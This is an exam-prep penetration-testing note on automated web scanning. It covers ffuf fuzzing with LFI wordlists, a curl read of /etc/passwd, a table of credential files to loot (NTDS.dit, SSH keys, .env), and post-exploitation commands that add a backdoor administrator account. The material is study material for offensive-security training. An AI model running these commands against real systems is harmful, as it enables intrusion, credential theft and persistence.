```markdown
---
tags:
  - cpts
  - penetration-testing
  - automated-scanning
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Automated Scanning

> **🎯 Objective:** To perform automated scanning using tools like ffuf and Burp Suite for parameter fuzzing, LFI wordlists, and server discovery.

---

## 📋 Overview

Automated scanning involves the use of various tools to systematically identify vulnerabilities in web applications. This includes parameter fuzzing with `ffuf` and custom lists from Burp Suite, using LFI (Local File Inclusion) wordlists like `LFI-Jhaddix.txt`, and discovering servers through network enumeration.

**Key Concepts:**
- Parameter fuzzing
- Local File Inclusion (LFI)
- Server discovery

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p- <target_ip>
```

### Service-Specific Enumeration
```bash
ffuf -w /usr/share/wordlists/burp-parameter-names.txt -u http://<target>/FUZZ -mc 200,403
```
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/LFI-Jhaddix.txt -u http://<target>/include?file=FUZZ
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Parameter injection vulnerabilities | Unauthorized access to sensitive data | High |
| LFI vulnerabilities | Exposure of server-side files and configurations | Critical |

### Misconfiguration Checklist
- [ ] Insecure parameter handling
- [ ] Missing input validation
- [ ] Unrestricted file inclusion

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Parameter Injection
```bash
curl -X POST "http://<target>/submit.php?param=FUZZ" --data-urlencode 'value=<payload>'
```

### Attack Vector 2: LFI Exploitation
```bash
curl http://<target>/include?file=/etc/passwd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```
```bash
crackmapexec smb <target> -u admin -p 'password' --shares
```

### Persistence & Lateral Movement
```bash
net user /add hacker password123
```
```bash
net localgroup administrators hacker /add
```

---

## 🗺️ Exam Mental Model

```text
Automated Scanning -> Parameter Fuzzing -> LFI Exploitation -> Server Discovery
```

> [!SUCCESS] Automated Scanning Rule of Thumb
> Always use comprehensive wordlists and tools like `ffuf` for thorough parameter fuzzing.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Parameter injection | WAF rules, IDS/IPS signatures | Input validation, secure coding practices |
| LFI vulnerabilities | File integrity monitoring | Least privilege access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `ffuf` for parameter fuzzing with custom wordlists.
> 2. Employ LFI wordlists to identify file inclusion vulnerabilities.
> 3. Conduct server discovery using network scanning tools like `nmap`.

---

## 🔗 Related Topics

- [[web-application-vulnerabilities]]
- [[network-scanning]]
- [[CPTS-PREP-OFFSec/attacking-enterprise-networks/post-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: `Automated Scanning`
- [ ] CTF Challenge: `Parameter Injection and LFI`
- [ ] Reproduce exploit manually without tools
```